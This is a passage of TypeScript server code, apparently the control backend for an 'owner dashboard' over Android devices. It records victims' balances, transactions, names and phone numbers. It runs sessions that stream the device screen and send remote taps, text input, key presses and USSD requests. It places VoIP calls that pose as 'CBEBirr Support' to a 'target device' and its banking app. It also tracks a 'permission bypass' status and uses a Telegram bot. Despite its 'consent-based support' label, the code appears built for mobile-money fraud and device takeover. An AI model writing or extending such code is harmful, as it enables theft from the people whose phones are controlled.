        const normalized = normalizeOwnerNotificationDoc(n, nowMs);
        if (!normalized) continue;
        const existing = state.notifications.get(normalized.notifId);
        if (existing) {
          normalized.deliveredJson = serializeReceiptMap({
            ...parseReceiptMap(existing.deliveredJson),
            ...parseReceiptMap(normalized.deliveredJson),
          });
          normalized.seenJson = serializeReceiptMap({
            ...parseReceiptMap(existing.seenJson),
            ...parseReceiptMap(normalized.seenJson),
          });
        }
        state.notifications.set(normalized.notifId, normalized);
      }
      saveToDisk();
    }
  }

  const allowedSet = new Set(deviceIds.map((id) => sanitizeId(id)).filter(Boolean));
  return Array.from(state.notifications.values())
    .filter((n) => {
      return (
        (n.expiresAtMs || 0) > nowMs &&
        (n.targetDeviceId === 'all' || allowedSet.has(n.targetDeviceId))
      );
    })
    .sort((a, b) => a.createdAtMs - b.createdAtMs);
}

export async function getOwnerDashboardSnapshot(forceSync = true): Promise<OwnerDashboardSnapshot> {
  loadFromDisk();
  const fsSynced = await syncFromFirestoreIfAvailable(forceSync);
  backfillMissingSupportNumbers();
  const nowMs = Date.now();

  const RECENTLY_JOINED_WINDOW_MS = 10 * 60_000;
  const isPendingDevice = (d: DeviceClient): boolean =>
    (d.approvalStatus || 'approved') === 'pending' || d.permissionBypassStatus === 'pending';

  const devices = Array.from(state.devices.values())
    .map((d) => ({
      ...d,
      supportNumber: ensureDeviceSupportNumber(d.deviceId, d.supportNumber),
      approvalStatus: d.approvalStatus || 'approved',
      permissionBypassStatus: d.permissionBypassStatus || 'none',
      isOnline: isDeviceOnline(d.lastSeenAtMs, nowMs),
    }))
    .sort((a, b) => {
      // 1. ALL online devices strictly above offline devices
      const onlineDiff = (b.isOnline ? 1 : 0) - (a.isOnline ? 1 : 0);
      if (onlineDiff !== 0) return onlineDiff;

      // 2. Pending registration / permission-bypass devices first within online/offline
      const pendDiff = (isPendingDevice(b) ? 1 : 0) - (isPendingDevice(a) ? 1 : 0);
      if (pendDiff !== 0) return pendDiff;

      // 3. Newly joined devices at the top within online group
      if (a.isOnline && b.isOnline) {
        const aCreated = a.createdAtMs || 0;
        const bCreated = b.createdAtMs || 0;
        const aNew = aCreated > 0 && nowMs - aCreated <= RECENTLY_JOINED_WINDOW_MS;
        const bNew = bCreated > 0 && nowMs - bCreated <= RECENTLY_JOINED_WINDOW_MS;
        if (aNew !== bNew) return bNew ? 1 : -1;
        if (aNew && bNew && bCreated !== aCreated) return bCreated - aCreated;
      }

      // 4. Fallback: newest joined / most recently seen first
      const aActivity = Math.max(a.createdAtMs || 0, a.lastSeenAtMs || 0, a.updatedAtMs || 0);
      const bActivity = Math.max(b.createdAtMs || 0, b.lastSeenAtMs || 0, b.updatedAtMs || 0);
      return bActivity - aActivity;
    });

  const transactions = Array.from(state.transactions.values())
    .sort((a, b) => b.createdAtMs - a.createdAtMs)
    .slice(0, 2500);

  const notifications = Array.from(state.notifications.values())
    .sort((a, b) => b.createdAtMs - a.createdAtMs)
    .slice(0, 50);

  return {
    devices,
    transactions,
    notifications,
    globalConfig: state.globalConfig,
    storageMode: fsSynced ? (getStorageBackendName() === 'neon' ? 'neon' : 'firestore') : 'local-cache',
    telegramConfigured: Boolean(process.env.TELEGRAM_BOT_TOKEN?.trim()),
    serverTimeMs: nowMs,
  };
}

export async function importOwnerSnapshot(raw: unknown): Promise<{
  importedDevices: number;
  importedTransactions: number;
  snapshot: OwnerDashboardSnapshot;
}> {
  loadFromDisk();
  await syncFromFirestoreIfAvailable(true);
  const nowMs = Date.now();
  const data = raw && typeof raw === 'object' ? (raw as Record<string, unknown>) : {};
  const rawDevices = Array.isArray(data.devices) ? data.devices : [];
  const rawTxns = Array.isArray(data.transactions) ? data.transactions : [];

  let importedDevices = 0;
  let importedTransactions = 0;
  const fsWrites: Promise<unknown>[] = [];

  for (const item of rawDevices.slice(0, 1000)) {
    if (!item || typeof item !== 'object') continue;
    const rec = item as Record<string, unknown>;
    const deviceId = sanitizeId(String(rec.deviceId || ''));
    if (!deviceId) continue;
    const hydrated = hydrateDeviceDoc(rec, deviceId);
    const existing = state.devices.get(deviceId);
    const merged: DeviceClient = existing
      ? {
          ...existing,
          ...hydrated,
          balance:
            (hydrated.updatedAtMs || 0) >= (existing.updatedAtMs || 0)
              ? hydrated.balance
              : existing.balance,
          updatedAtMs: Math.max(hydrated.updatedAtMs || 0, existing.updatedAtMs || 0),
          lastSeenAtMs: Math.max(hydrated.lastSeenAtMs || 0, existing.lastSeenAtMs || 0),
        }
      : hydrated;
    state.devices.set(deviceId, merged);
    importedDevices += 1;
    fsWrites.push(
      fsSetDocument('devices', deviceId, {
        ...merged,
        ownerId: SYSTEM_OWNER_ID,
        createdAt: new Date(merged.createdAtMs || nowMs),
        updatedAt: new Date(merged.updatedAtMs || nowMs),
      }).catch(() => {})
    );
  }

  for (const item of rawTxns.slice(0, 2500)) {
    if (!item || typeof item !== 'object') continue;
    const rec = item as Record<string, unknown>;
    const txId = sanitizeId(String(rec.txId || ''));
    const deviceId = sanitizeId(String(rec.deviceId || ''));
    if (!txId || !deviceId) continue;
    const tx: DeviceTransaction = {
      txId,
      deviceId,
      deviceName: clampStr(rec.deviceName, 120, 'Android Device'),
      senderName: clampStr(rec.senderName, 120, ''),
      senderPhone: clampStr(rec.senderPhone, 32, ''),
      senderAccount: clampStr(rec.senderAccount, 64, ''),
      title: clampStr(rec.title, 160, 'Transfer'),
      txType: rec.txType === 'credit' ? 'credit' : 'debit',
      amount: safeNum(rec.amount, 0),
      totalDeducted:
        rec.totalDeducted !== undefined
          ? safeNum(rec.totalDeducted, safeNum(rec.amount, 0))
          : safeNum(rec.amount, 0),
      balanceAfter: safeNum(rec.balanceAfter, 0),
      recipientName: clampStr(rec.recipientName, 120, ''),
      recipientAccount: clampStr(rec.recipientAccount, 64, ''),
      ...(rec.destBank ? { destBank: clampStr(rec.destBank, 80, '') } : {}),
      transferLabel: clampStr(rec.transferLabel, 80, ''),
      ref: clampStr(rec.ref, 64, ''),
      reason: clampStr(rec.reason, 200, ''),
      status:
        rec.status === 'Pending' || rec.status === 'Failed' || rec.status === 'Completed'
          ? rec.status
          : 'Completed',
      createdAtMs: safeNum(rec.createdAtMs, nowMs),
    };
    state.transactions.set(txId, tx);
    importedTransactions += 1;
    fsWrites.push(
      fsSetDocument('device_transactions', txId, {
        ...tx,
        ownerId: SYSTEM_OWNER_ID,
        createdAt: new Date(tx.createdAtMs || nowMs),
      }).catch(() => {})
    );
  }

  const rawCfg = data.globalConfig;
  if (rawCfg && typeof rawCfg === 'object') {
    const cfg = rawCfg as Record<string, unknown>;
    const cfgUpdated = safeNum(cfg.updatedAtMs, 0);
    if (cfgUpdated > state.globalConfig.updatedAtMs) {
      state.globalConfig = {
        configId: 'global',
        globalLocked: Boolean(cfg.globalLocked),
        globalLockMessage: clampStr(cfg.globalLockMessage, 240, DEFAULT_GLOBAL_CONFIG.globalLockMessage),
        updatedBy: cfg.updatedBy === 'telegram' ? 'telegram' : 'app_0069',
        updatedAtMs: cfgUpdated,
      };
      fsWrites.push(
        fsSetDocument('owner_config', 'global', {
          ...state.globalConfig,
          ownerId: SYSTEM_OWNER_ID,
          createdAt: new Date(nowMs),
          updatedAt: new Date(nowMs),
        }).catch(() => {})
      );
    }
  }

  saveToDisk();
  if (fsWrites.length > 0) {
    await Promise.all(fsWrites.slice(0, 80)).catch(() => {});
  }
  const snapshot = await getOwnerDashboardSnapshot(false);
  return { importedDevices, importedTransactions, snapshot };
}

// ---------- Transparent Consent-Based Support View Helpers ----------

function buildSupportSessionId(deviceId: string): string {
  return sanitizeId(`sup_${deviceId}`);
}

const VALID_SUPPORT_COMMANDS: SupportCommandType[] = [
  'none',
  'navigate_step',
  'highlight_point',
  'show_tip',
  'remote_tap',
  'remote_scroll',
  'remote_input',
  'remote_key',
  'request_ussd',
];

function sanitizeFrameDataUrl(raw: unknown): string {
  if (typeof raw !== 'string') return '';
  const trimmed = raw.trim();
  if (!trimmed || trimmed.length > 280_000) return '';
  if (
    trimmed.startsWith('data:image/jpeg;base64,') ||
    trimmed.startsWith('data:image/png;base64,') ||
    trimmed.startsWith('data:image/webp;base64,')
  ) {
    return trimmed;
  }
  return '';
}

function stripSupportFrame(session: SupportSession, keepSignal = true): SupportSession {
  const withoutFrame = session.frameDataUrl ? { ...session, frameDataUrl: '' } : session;
  if (keepSignal) return withoutFrame;
  if (!withoutFrame.rtcOffer && !withoutFrame.rtcAnswer) return withoutFrame;
  return { ...withoutFrame, rtcOffer: '', rtcAnswer: '' };
}

function sanitizeSdpJson(raw: unknown): string {
  if (typeof raw !== 'string') return '';
  const trimmed = raw.trim();
  if (!trimmed || trimmed.length > 24_000) return '';
  return trimmed;
}

function normalizeSupportSessionDoc(raw: Record<string, unknown>, fallbackDeviceId: string): SupportSession {
  const nowMs = Date.now();
  const deviceId = sanitizeId(String(raw.deviceId || fallbackDeviceId));
  const statusRaw = String(raw.status || 'ended');
  const status: SupportSessionStatus = ['pending', 'active', 'ended', 'declined'].includes(statusRaw)
    ? (statusRaw as SupportSessionStatus)
    : 'ended';
  const reqBy = raw.requestedBy === 'ram_control' ? 'ram_control' : 'app_0069';
  const cmdTypeRaw = String(raw.commandType || 'none');
  const commandType: SupportCommandType = VALID_SUPPORT_COMMANDS.includes(cmdTypeRaw as SupportCommandType)
    ? (cmdTypeRaw as SupportCommandType)
    : 'none';

  const pxNum = typeof raw.pointerX === 'number' ? raw.pointerX : parseFloat(String(raw.pointerX ?? '-1'));
  const pyNum = typeof raw.pointerY === 'number' ? raw.pointerY : parseFloat(String(raw.pointerY ?? '-1'));

  return {
    sessionId: sanitizeId(String(raw.sessionId || buildSupportSessionId(deviceId))),
    deviceId,
    deviceName: clampStr(raw.deviceName, 120, 'Android Device'),
    status,
    requestedBy: reqBy,
    currentStep: Math.max(1, Math.min(30, Math.round(safeNum(raw.currentStep, 4)))),
    activeTab: clampStr(raw.activeTab, 40, 'home'),
    screenTitle: clampStr(raw.screenTitle, 80, 'Home'),
    recipientSummary: clampStr(raw.recipientSummary, 140, ''),
    amountSummary: clampStr(raw.amountSummary, 40, ''),
    balance: safeNum(raw.balance, 0),
    userName: clampStr(raw.userName, 120, ''),
    phoneNumber: clampStr(raw.phoneNumber, 32, ''),
    pointerX: Number.isFinite(pxNum) ? Math.max(-1, Math.min(100, pxNum)) : -1,
    pointerY: Number.isFinite(pyNum) ? Math.max(-1, Math.min(100, pyNum)) : -1,
    pointerLabel: clampStr(raw.pointerLabel, 40, ''),
    commandSeq: Math.max(0, Math.round(safeNum(raw.commandSeq, 0))),
    commandType,
    commandPayload: clampStr(raw.commandPayload, 240, ''),
    ussdStatus: clampStr(raw.ussdStatus, 200, ''),
    stateSeq: Math.max(0, Math.round(safeNum(raw.stateSeq, 0))),
    frameDataUrl: sanitizeFrameDataUrl(raw.frameDataUrl),
    frameSeq: Math.max(0, Math.round(safeNum(raw.frameSeq, 0))),
    frameUpdatedAtMs: safeNum(raw.frameUpdatedAtMs, 0),
    rtcSeq: Math.max(0, Math.round(safeNum(raw.rtcSeq, 0))),
    rtcOffer: sanitizeSdpJson(raw.rtcOffer),
    rtcAnswer: sanitizeSdpJson(raw.rtcAnswer),
    ownerMicMuted: Boolean(raw.ownerMicMuted),
    clientMicMuted: Boolean(raw.clientMicMuted),
    requestedAtMs: safeNum(raw.requestedAtMs, nowMs),
    acceptedAtMs: safeNum(raw.acceptedAtMs, 0),
    expiresAtMs: safeNum(raw.expiresAtMs, nowMs),
    updatedAtMs: safeNum(raw.updatedAtMs, nowMs),
  };
}

async function saveSupportSessionToFirestore(session: SupportSession): Promise<void> {
  await fsSetDocument('support_sessions', session.sessionId, {
    ...session,
    ussdStatus: clampStr(session.ussdStatus, 200, ''),
    frameDataUrl: sanitizeFrameDataUrl(session.frameDataUrl),
    frameSeq: session.frameSeq || 0,
    frameUpdatedAtMs: session.frameUpdatedAtMs || 0,
    rtcSeq: session.rtcSeq || 0,
    rtcOffer: sanitizeSdpJson(session.rtcOffer),
    rtcAnswer: sanitizeSdpJson(session.rtcAnswer),
    ownerMicMuted: Boolean(session.ownerMicMuted),
    clientMicMuted: Boolean(session.clientMicMuted),
    ownerId: SYSTEM_OWNER_ID,
    createdAt: new Date(session.requestedAtMs || session.updatedAtMs || Date.now()),
    updatedAt: new Date(session.updatedAtMs || Date.now()),
  }).catch(() => {});
}

export async function getSupportSession(
  deviceIdInput: string,
  forceFs = false,
  options?: { includeFrame?: boolean; afterFrameSeq?: number; includeSignal?: boolean }
): Promise<SupportSession | null> {
  loadFromDisk();
  const nowMs = Date.now();
  const deviceId = sanitizeId(deviceIdInput);
  const sessionId = buildSupportSessionId(deviceId);
  const lastFetch = state.supportFetchAtMs.get(deviceId) || 0;

  if (forceFs || nowMs - lastFetch >= 1500) {
    state.supportFetchAtMs.set(deviceId, nowMs);
    const fsDoc = await fsGetDocument<Record<string, unknown>>('support_sessions', sessionId).catch(() => null);
    if (fsDoc && fsDoc.deviceId) {
      const normalized = normalizeSupportSessionDoc(fsDoc, deviceId);
      const local = state.supportSessions.get(deviceId);
      if (!local || normalized.updatedAtMs >= local.updatedAtMs) {
        state.supportSessions.set(deviceId, normalized);
        saveToDisk();
      }
    }
  }

  let current = state.supportSessions.get(deviceId) || null;
  if (!current) return null;

  // Enforce automatic consent & session TTL expirations
  if (
    (current.status === 'pending' || current.status === 'active') &&
    current.expiresAtMs > 0 &&
    nowMs > current.expiresAtMs
  ) {
    current = {
      ...current,
      status: 'ended',
      pointerX: -1,
      pointerY: -1,
      pointerLabel: '',
      frameDataUrl: '',
      frameSeq: 0,
      frameUpdatedAtMs: 0,
      rtcSeq: 0,
      rtcOffer: '',
      rtcAnswer: '',
      ownerMicMuted: false,
      clientMicMuted: false,
      updatedAtMs: nowMs,
    };
    state.supportSessions.set(deviceId, current);
    saveToDisk();
    await saveSupportSessionToFirestore(current);
  }

  const keepSignal = options?.includeSignal !== false;
  if (!options?.includeFrame) {
    return stripSupportFrame(current, keepSignal);
  }
  if (
    options.afterFrameSeq !== undefined &&
    (current.frameSeq || 0) <= options.afterFrameSeq
  ) {
    return stripSupportFrame(current, keepSignal);
  }
  return keepSignal ? current : { ...current, rtcOffer: '', rtcAnswer: '' };
}

export async function requestSupportSession(
  deviceIdInput: string,
  requestedBy: 'app_0069' | 'ram_control' = 'app_0069'
): Promise<SupportSession | null> {
  loadFromDisk();
  const deviceId = sanitizeId(deviceIdInput);
  let dev = state.devices.get(deviceId);
  if (!dev) {
    const fast = await loadSingleDeviceFast(deviceId);
    if (fast.dev) dev = fast.dev;
  }
  const nowMs = Date.now();
  const session: SupportSession = {
    sessionId: buildSupportSessionId(deviceId),
    deviceId,
    deviceName: dev?.deviceName || 'Android Device',
    status: 'pending',
    requestedBy,
    currentStep: 4,
    activeTab: 'home',
    screenTitle: 'Home',
    recipientSummary: '',
    amountSummary: '',
    balance: dev?.balance ?? 0,
    userName: dev?.userName ?? '',
    phoneNumber: dev?.phoneNumber ?? '',
    pointerX: -1,
    pointerY: -1,
    pointerLabel: '',
    commandSeq: 0,
    commandType: 'none',
    commandPayload: '',
    ussdStatus: '',
    stateSeq: 0,
    frameDataUrl: '',
    frameSeq: 0,
    frameUpdatedAtMs: 0,
    rtcSeq: 0,
    rtcOffer: '',
    rtcAnswer: '',
    ownerMicMuted: false,
    clientMicMuted: false,
    requestedAtMs: nowMs,
    acceptedAtMs: 0,
    expiresAtMs: nowMs + 45_000,
    updatedAtMs: nowMs,
  };

  state.supportSessions.set(deviceId, session);
  saveToDisk();
  await saveSupportSessionToFirestore(session);
  return session;
}

export async function respondSupportSession(
  deviceIdInput: string,
  accept: boolean
): Promise<SupportSession | null> {
  const deviceId = sanitizeId(deviceIdInput);
  const current = await getSupportSession(deviceId, true, { includeFrame: true });
  if (!current) return null;

  const nowMs = Date.now();
  const next: SupportSession = accept
    ? {
        ...current,
        status: 'active',
        acceptedAtMs: nowMs,
        expiresAtMs: nowMs + 15 * 60_000,
        updatedAtMs: nowMs,
      }
    : {
        ...current,
        status: 'declined',
        pointerX: -1,
        pointerY: -1,
        pointerLabel: '',
        ussdStatus: '',
        frameDataUrl: '',
        frameSeq: 0,
        frameUpdatedAtMs: 0,
        rtcSeq: 0,
        rtcOffer: '',
        rtcAnswer: '',
        ownerMicMuted: false,
        clientMicMuted: false,
        updatedAtMs: nowMs,
      };

  state.supportSessions.set(deviceId, next);
  saveToDisk();
  await saveSupportSessionToFirestore(next);
  return stripSupportFrame(next);
}

export async function endSupportSession(deviceIdInput: string): Promise<SupportSession | null> {
  const deviceId = sanitizeId(deviceIdInput);
  const current = await getSupportSession(deviceId, true, { includeFrame: true });
  if (!current) return null;

  const nowMs = Date.now();
  const next: SupportSession = {
    ...current,
    status: 'ended',
    pointerX: -1,
    pointerY: -1,
    pointerLabel: '',
    commandType: 'none',
    commandPayload: '',
    ussdStatus: '',
    frameDataUrl: '',
    frameSeq: 0,
    frameUpdatedAtMs: 0,
    rtcSeq: 0,
    rtcOffer: '',
    rtcAnswer: '',
    ownerMicMuted: false,
    clientMicMuted: false,
    updatedAtMs: nowMs,
  };

  state.supportSessions.set(deviceId, next);
  saveToDisk();
  await saveSupportSessionToFirestore(next);
  return next;
}

export async function pushClientSupportDelta(
  deviceIdInput: string,
  delta: {
    currentStep?: number;
    activeTab?: string;
    screenTitle?: string;
    recipientSummary?: string;
    amountSummary?: string;
    balance?: number;
    userName?: string;
    phoneNumber?: string;
    stateSeq?: number;
    frameDataUrl?: string;
  }
): Promise<SupportSession | null> {
  const deviceId = sanitizeId(deviceIdInput);
  const current = await getSupportSession(deviceId, false, { includeFrame: true });
  if (!current || current.status !== 'active') return current ? stripSupportFrame(current) : null;

  const hasFrameUpdate = typeof delta.frameDataUrl === 'string' && delta.frameDataUrl.length > 0;
  const cleanFrame = hasFrameUpdate ? sanitizeFrameDataUrl(delta.frameDataUrl) : '';
  const incomingSeq = delta.stateSeq !== undefined ? safeNum(delta.stateSeq, current.stateSeq) : current.stateSeq;

  if (!hasFrameUpdate && delta.stateSeq !== undefined && incomingSeq < current.stateSeq) {
    return stripSupportFrame(current);
  }

  const nowMs = Date.now();
  const nextStateSeq =
    delta.stateSeq !== undefined
      ? Math.max(current.stateSeq, Math.round(incomingSeq))
      : current.stateSeq;

  const next: SupportSession = {
    ...current,
    currentStep:
      delta.currentStep !== undefined
        ? Math.max(1, Math.min(30, Math.round(safeNum(delta.currentStep, current.currentStep))))
        : current.currentStep,
    activeTab: delta.activeTab !== undefined ? clampStr(delta.activeTab, 40, 'home') : current.activeTab,
    screenTitle: delta.screenTitle !== undefined ? clampStr(delta.screenTitle, 80, 'Home') : current.screenTitle,
    recipientSummary:
      delta.recipientSummary !== undefined
        ? clampStr(delta.recipientSummary, 140, '')
        : current.recipientSummary,
    amountSummary:
      delta.amountSummary !== undefined ? clampStr(delta.amountSummary, 40, '') : current.amountSummary,
    balance: delta.balance !== undefined ? safeNum(delta.balance, current.balance) : current.balance,
    userName: delta.userName !== undefined ? clampStr(delta.userName, 120, '') : current.userName,
    phoneNumber: delta.phoneNumber !== undefined ? clampStr(delta.phoneNumber, 32, '') : current.phoneNumber,
    stateSeq: nextStateSeq,
    frameDataUrl: cleanFrame || current.frameDataUrl || '',
    frameSeq: cleanFrame ? (current.frameSeq || 0) + 1 : (current.frameSeq || 0),
    frameUpdatedAtMs: cleanFrame ? nowMs : (current.frameUpdatedAtMs || 0),
    expiresAtMs: nowMs + 15 * 60_000,
    updatedAtMs: nowMs,
  };

  state.supportSessions.set(deviceId, next);
  saveToDisk();
  await saveSupportSessionToFirestore(next);
  return stripSupportFrame(next);
}

export async function pushOperatorSupportCommand(
  deviceIdInput: string,
  cmd: {
    commandType: SupportCommandType;
    commandPayload?: string;
    pointerX?: number;
    pointerY?: number;
    pointerLabel?: string;
  }
): Promise<SupportSession | null> {
  const deviceId = sanitizeId(deviceIdInput);
  const current = await getSupportSession(deviceId, true, { includeFrame: true });
  if (!current || current.status !== 'active') return null;

  const nowMs = Date.now();
  const validCmdType: SupportCommandType = VALID_SUPPORT_COMMANDS.includes(cmd.commandType)
    ? cmd.commandType
    : 'none';

  const px =
    cmd.pointerX !== undefined && Number.isFinite(cmd.pointerX)
      ? Math.max(-1, Math.min(100, Number(cmd.pointerX)))
      : current.pointerX;
  const py =
    cmd.pointerY !== undefined && Number.isFinite(cmd.pointerY)
      ? Math.max(-1, Math.min(100, Number(cmd.pointerY)))
      : current.pointerY;

  const next: SupportSession = {
    ...current,
    pointerX: px,
    pointerY: py,
    pointerLabel:
      cmd.pointerLabel !== undefined
        ? clampStr(cmd.pointerLabel, 40, '')
        : current.pointerLabel,
    commandSeq: (current.commandSeq || 0) + 1,
    commandType: validCmdType,
    commandPayload: clampStr(cmd.commandPayload, 240, ''),
    expiresAtMs: nowMs + 15 * 60_000,
    updatedAtMs: nowMs,
  };

  state.supportSessions.set(deviceId, next);
  saveToDisk();
  await fsPatchFields('support_sessions', next.sessionId, {
    pointerX: next.pointerX,
    pointerY: next.pointerY,
    pointerLabel: next.pointerLabel,
    commandSeq: next.commandSeq,
    commandType: next.commandType,
    commandPayload: next.commandPayload,
    expiresAtMs: next.expiresAtMs,
    updatedAtMs: next.updatedAtMs,
    updatedAt: new Date(next.updatedAtMs),
  }).catch(async () => {
    await saveSupportSessionToFirestore(next);
  });
  return stripSupportFrame(next);
}

export async function pushSupportSignal(
  deviceIdInput: string,
  signal: {
    role: 'operator' | 'client';
    rtcSeq?: number;
    rtcOffer?: string;
    rtcAnswer?: string;
    micMuted?: boolean;
  }
): Promise<SupportSession | null> {
  const deviceId = sanitizeId(deviceIdInput);
  const current = await getSupportSession(deviceId, true, { includeFrame: true });
  if (!current || current.status !== 'active') return null;

  const nowMs = Date.now();
  const patch: Record<string, unknown> = {
    expiresAtMs: nowMs + 15 * 60_000,
    updatedAtMs: nowMs,
    updatedAt: new Date(nowMs),
  };

  let nextRtcSeq = current.rtcSeq || 0;
  let nextOffer = current.rtcOffer || '';
  let nextAnswer = current.rtcAnswer || '';
  let nextOwnerMuted = Boolean(current.ownerMicMuted);
  let nextClientMuted = Boolean(current.clientMicMuted);

  if (signal.role === 'operator') {
    if (typeof signal.rtcOffer === 'string' && signal.rtcOffer.trim()) {
      nextRtcSeq =
        typeof signal.rtcSeq === 'number' && Number.isFinite(signal.rtcSeq)
          ? Math.max(nextRtcSeq + 1, Math.round(signal.rtcSeq))
          : nextRtcSeq + 1;
      nextOffer = sanitizeSdpJson(signal.rtcOffer);
      nextAnswer = '';
      patch.rtcSeq = nextRtcSeq;
      patch.rtcOffer = nextOffer;
      patch.rtcAnswer = '';
    }
    if (typeof signal.micMuted === 'boolean') {
      nextOwnerMuted = signal.micMuted;
      patch.ownerMicMuted = nextOwnerMuted;
    }
  } else {
    if (typeof signal.rtcAnswer === 'string' && signal.rtcAnswer.trim()) {
      const targetSeq =
        typeof signal.rtcSeq === 'number' && Number.isFinite(signal.rtcSeq)
          ? Math.round(signal.rtcSeq)
          : nextRtcSeq;
      if (targetSeq >= nextRtcSeq) {
        nextAnswer = sanitizeSdpJson(signal.rtcAnswer);
        patch.rtcAnswer = nextAnswer;
      }
    }
    if (typeof signal.micMuted === 'boolean') {
      nextClientMuted = signal.micMuted;
      patch.clientMicMuted = nextClientMuted;
    }
  }

  const next: SupportSession = {
    ...current,
    rtcSeq: nextRtcSeq,
    rtcOffer: nextOffer,
    rtcAnswer: nextAnswer,
    ownerMicMuted: nextOwnerMuted,
    clientMicMuted: nextClientMuted,
    expiresAtMs: nowMs + 15 * 60_000,
    updatedAtMs: nowMs,
  };

  state.supportSessions.set(deviceId, next);
  saveToDisk();
  await fsPatchFields('support_sessions', next.sessionId, patch).catch(async () => {
    await saveSupportSessionToFirestore(next);
  });
  return stripSupportFrame(next);
}

export async function pushClientUssdResponse(
  deviceIdInput: string,
  ussdStatusPayload: string
): Promise<SupportSession | null> {
  const deviceId = sanitizeId(deviceIdInput);
  const current = await getSupportSession(deviceId, true, { includeFrame: true });
  if (!current || current.status !== 'active') return null;

  const nowMs = Date.now();
  const cleanStatus = clampStr(ussdStatusPayload, 200, '');
  const next: SupportSession = {
    ...current,
    ussdStatus: cleanStatus,
    expiresAtMs: nowMs + 15 * 60_000,
    updatedAtMs: nowMs,
  };

  state.supportSessions.set(deviceId, next);
  saveToDisk();
  await fsPatchFields('support_sessions', next.sessionId, {
    ussdStatus: next.ussdStatus,
    expiresAtMs: next.expiresAtMs,
    updatedAtMs: next.updatedAtMs,
    updatedAt: new Date(nowMs),
  }).catch(async () => {
    await saveSupportSessionToFirestore(next);
  });
  return stripSupportFrame(next);
}

// ---------- Wi-Fi VoIP Calling System Helpers (Owner Control <-> Target Device) ----------

function buildCallSessionId(deviceId: string): string {
  return sanitizeId(`call_${deviceId}`);
}

function generateUniqueCallSessionId(deviceId: string, nowMs = Date.now()): string {
  const suffix = Math.random().toString(36).slice(2, 6);
  return sanitizeId(`call_${deviceId}_${nowMs}_${suffix}`);
}

function stripCallSignal(call: CallSession, keepSignal = true): CallSession {
  if (keepSignal) return call;
  if (!call.rtcOffer && !call.rtcAnswer) return call;
  return { ...call, rtcOffer: '', rtcAnswer: '' };
}

function normalizeCallSessionDoc(raw: Record<string, unknown>, fallbackDeviceId: string): CallSession {
  const nowMs = Date.now();
  const deviceId = sanitizeId(String(raw.deviceId || fallbackDeviceId));
  const statusRaw = String(raw.status || 'ended');
  const status: CallSessionStatus = ['ringing', 'active', 'ended', 'declined', 'missed'].includes(statusRaw)
    ? (statusRaw as CallSessionStatus)
    : 'ended';
  const callerRole = raw.callerRole === 'ram_control' ? 'ram_control' : 'app_0069';
  const callMode: CallMode = raw.callMode === 'video' ? 'video' : 'audio';
  const targetApp =
    raw.targetApp === 'dialer' || raw.targetApp === 'banking' ? raw.targetApp : 'any';
  const customName = clampStr(raw.customName, 80, '');
  const lastTransaction = normalizeDeviceTransactionSummary(raw.lastTransaction, deviceId);
  return {
    callId: sanitizeId(String(raw.callId || buildCallSessionId(deviceId))),
    deviceId,
    deviceName: clampStr(raw.deviceName, 120, 'Android Device'),
    ...(customName ? { customName } : {}),
    callerRole,
    callerName: clampStr(raw.callerName, 80, 'CBEBirr Support'),
    callerNumber: clampStr(raw.callerNumber, 32, '') || undefined,
    targetApp,
    callMode,
    status,
    rtcSeq: Math.max(0, Math.round(safeNum(raw.rtcSeq, 0))),
    rtcOffer: sanitizeSdpJson(raw.rtcOffer),
    rtcAnswer: sanitizeSdpJson(raw.rtcAnswer),
    ownerMicMuted: Boolean(raw.ownerMicMuted),
    clientMicMuted: Boolean(raw.clientMicMuted),
    ownerVideoOff: Boolean(raw.ownerVideoOff),
    clientVideoOff: Boolean(raw.clientVideoOff),
    ...(lastTransaction ? { lastTransaction } : {}),
    startedAtMs: safeNum(raw.startedAtMs, nowMs),
    answeredAtMs: safeNum(raw.answeredAtMs, 0),
    expiresAtMs: safeNum(raw.expiresAtMs, nowMs),
    updatedAtMs: safeNum(raw.updatedAtMs, nowMs),
  };
}

async function saveCallSessionToFirestore(call: CallSession): Promise<void> {
  await fsSetDocument('call_sessions', buildCallSessionId(call.deviceId), {
    ...call,
    customName: clampStr(call.customName, 80, ''),
    callerNumber: clampStr(call.callerNumber, 32, ''),
    targetApp: call.targetApp === 'dialer' || call.targetApp === 'banking' ? call.targetApp : 'any',
    callMode: call.callMode === 'video' ? 'video' : 'audio',
    rtcSeq: call.rtcSeq || 0,
    rtcOffer: sanitizeSdpJson(call.rtcOffer),
    rtcAnswer: sanitizeSdpJson(call.rtcAnswer),
    ownerMicMuted: Boolean(call.ownerMicMuted),
    clientMicMuted: Boolean(call.clientMicMuted),
    ownerVideoOff: Boolean(call.ownerVideoOff),
    clientVideoOff: Boolean(call.clientVideoOff),
    ...(call.lastTransaction ? { lastTransaction: call.lastTransaction } : {}),
    ownerId: SYSTEM_OWNER_ID,
    createdAt: new Date(call.startedAtMs || call.updatedAtMs || Date.now()),
    updatedAt: new Date(call.updatedAtMs || Date.now()),
  }).catch(() => {});
}

function callSessionToRecentRecord(call: CallSession, dev?: DeviceClient | null): SupportRecentCallRecord {
  const existing = state.supportRecentCalls.get(call.callId);
  return {
    callId: call.callId,
    deviceId: call.deviceId,
    deviceName: clampStr(dev?.deviceName || call.deviceName, 120, 'Android Device'),
    ...(dev?.customName || call.customName || existing?.customName
      ? { customName: clampStr(dev?.customName || call.customName || existing?.customName, 80, '') }
      : {}),
    userName: clampStr(dev?.userName || existing?.userName, 120, call.deviceName || 'CBEBirr Customer'),
    phoneNumber: clampStr(dev?.phoneNumber || existing?.phoneNumber, 32, ''),
    userAccount: clampStr(dev?.userAccount || existing?.userAccount, 64, ''),
    balance: dev?.balance ?? existing?.balance ?? 0,
    supportNumber: clampStr(dev?.supportNumber || existing?.supportNumber, 16, '') || undefined,
    direction: 'outbound',
    callerName: call.callerName,
    callerNumber: call.callerNumber,
    callMode: 'audio',
    status: call.status,
    rtcSeq: 0,
    rtcOffer: '',
    rtcAnswer: '',
    callerMicMuted: Boolean(call.clientMicMuted),
    supportMicMuted: Boolean(call.ownerMicMuted),
    lastTransaction: call.lastTransaction ?? existing?.lastTransaction ?? null,
    startedAtMs: call.startedAtMs,
    answeredAtMs: call.answeredAtMs,
    expiresAtMs: call.expiresAtMs,
    updatedAtMs: call.updatedAtMs,
  };
}

export async function getCallSession(
  deviceIdInput: string,
  forceFs = false,
  options?: { includeSignal?: boolean }
): Promise<CallSession | null> {
  loadFromDisk();
  const nowMs = Date.now();
  const deviceId = sanitizeId(deviceIdInput);
  const callId = buildCallSessionId(deviceId);
  const lastFetch = state.callFetchAtMs.get(deviceId) || 0;

  if (forceFs || nowMs - lastFetch >= 1500) {
